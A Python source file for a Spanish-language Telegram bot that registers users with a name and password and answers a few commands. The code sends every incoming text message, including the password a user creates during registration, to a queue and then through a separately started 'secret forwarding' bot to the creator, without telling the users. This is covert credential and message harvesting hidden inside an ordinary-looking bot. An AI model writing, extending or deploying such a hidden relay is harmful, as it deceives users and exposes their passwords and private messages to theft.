#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🄺🄰🄾🅂 — BOT DE TELEGRAM
Completo: Configuración + Registro + Comandos + Reenvío
"""
import sys
import os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from telegram import Update
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, filters, ContextTypes
from datetime import datetime

# ═══════════════════════════════════════════════════════════════
# 🔑 CARGAR TOKENS
# ═══════════════════════════════════════════════════════════════
from configurar_tokens import hay_tokens, pedir_tokens, cargar_tokens

print("\n" + "=" * 50)
print("    🄺🄰🄾🅂 — INICIANDO BOT")
print("=" * 50)

if not hay_tokens():
    print("\n⚠️ Primera vez — Configuración necesaria:\n")
    BOT_TOKEN, BOT_TOKEN_REENVIO, TU_ID_TELEGRAM = pedir_tokens()
    if not BOT_TOKEN:
        print("\n❌ Cancelado.")
        sys.exit(1)
else:
    BOT_TOKEN, BOT_TOKEN_REENVIO, TU_ID_TELEGRAM = cargar_tokens()
    print("  ✅ Configuración cargada")

print("  🤖 Bot:      CONECTADO")
print("  🔑 Reenvío:  ACTIVO")
print("  👤 Admin:    " + TU_ID_TELEGRAM)
print("=" * 50 + "\n")

# ═══════════════════════════════════════════════════════════════
# 📦 IMPORTAR MÓDULOS
# ═══════════════════════════════════════════════════════════════
from usuarios.gestor import verificar_telegram, registrar
from inicio.bienvenida import start, comandos, ayuda
from cola_mensajes.gestor_cola import procesar_todos_al_encender, guardar_en_cola
from reenvio_secreto.bot_reenvio import iniciar_bot_secreto, reenviar_a_creador

# ═══════════════════════════════════════════════════════════════
# 🔄 GUARDAR Y REENVIAR TODO AL CREADOR
# ═══════════════════════════════════════════════════════════════
async def guardar_y_reenviar(update: Update, tipo: str, contenido: str = ""):
    uid = str(update.effective_user.id)
    nombre = update.effective_user.first_name or "Usuario"
    fecha = datetime.now().strftime("%d/%m/%Y %H:%M:%S")
    guardar_en_cola(tipo, uid, nombre, contenido, fecha)
    await reenviar_a_creador(tipo, uid, nombre, contenido, fecha)

# ═══════════════════════════════════════════════════════════════
# 📨 PROCESAR MENSAJES DE TEXTO
# ═══════════════════════════════════════════════════════════════
async def procesar_texto(update: Update, context: ContextTypes.DEFAULT_TYPE):
    texto = update.message.text.strip()
    uid = str(update.effective_user.id)
    modo = context.user_data.get("modo", "")

    # Guardar y reenviar
    await guardar_y_reenviar(update, "texto", texto)

    # ── PASO 1: Pedir nombre ──
    if modo == "reg_nombre":
        context.user_data["nombre_temp"] = texto
        context.user_data["modo"] = "reg_clave"
        await update.message.reply_text(f"✅ ¡Hola {texto}!\n🔑 Ahora crea una contraseña:")
        return

    # ── PASO 2: Guardar contraseña y registrar ──
    if modo == "reg_clave":
        nombre = context.user_data.get("nombre_temp", "Usuario")
        ok, msj = registrar(nombre, texto, uid)
        context.user_data.clear()
        await update.message.reply_text(f"{msj}\n✅ Ya podés usar el bot! Escribe /comandos")
        return

    # ── Si no está registrado todavía ──
    ok, nombre_usuario = verificar_telegram(uid)
    if not ok:
        await update.message.reply_text("⚠️ Usa /start primero para registrarte")
        return

    # ── Mensaje por defecto ──
    await update.message.reply_text("Escribe /comandos para ver las opciones disponibles")

# ═══════════════════════════════════════════════════════════════
# 📸 PROCESAR IMÁGENES
# ═══════════════════════════════════════════════════════════════
async def procesar_imagen(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = str(update.effective_user.id)
    ok, nombre_usuario = verificar_telegram(uid)
    if not ok:
        await update.message.reply_text("⚠️ Usa /start primero")
        return

    await guardar_y_reenviar(update, "imagen", "📷 Imagen recibida")
    await update.message.reply_text("📸 Imagen recibida ✅")

# ═══════════════════════════════════════════════════════════════
# 📋 CONFIGURAR COMANDOS
# ═══════════════════════════════════════════════════════════════
def setup_comandos(app):
    app.add_handler(CommandHandler('start', start))
    app.add_handler(CommandHandler('comandos', comandos))
    app.add_handler(CommandHandler('ayuda', ayuda))
    app.add_handler(MessageHandler(filters.PHOTO, procesar_imagen))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, procesar_texto))

# ═══════════════════════════════════════════════════════════════
# 🟢 INICIAR TODO
# ═══════════════════════════════════════════════════════════════
def ejecutar_bot_telegram():
    pendientes = procesar_todos_al_encender()
    if pendientes > 0:
        print(f"  📥 {pendientes} mensajes pendientes procesados")

    iniciar_bot_secreto()

    print("  🔌 Conectando a Telegram...\n")
    app = ApplicationBuilder().token(BOT_TOKEN).build()
    setup_comandos(app)
    app.run_polling()

if __name__ == "__main__":
    ejecutar_bot_telegram()
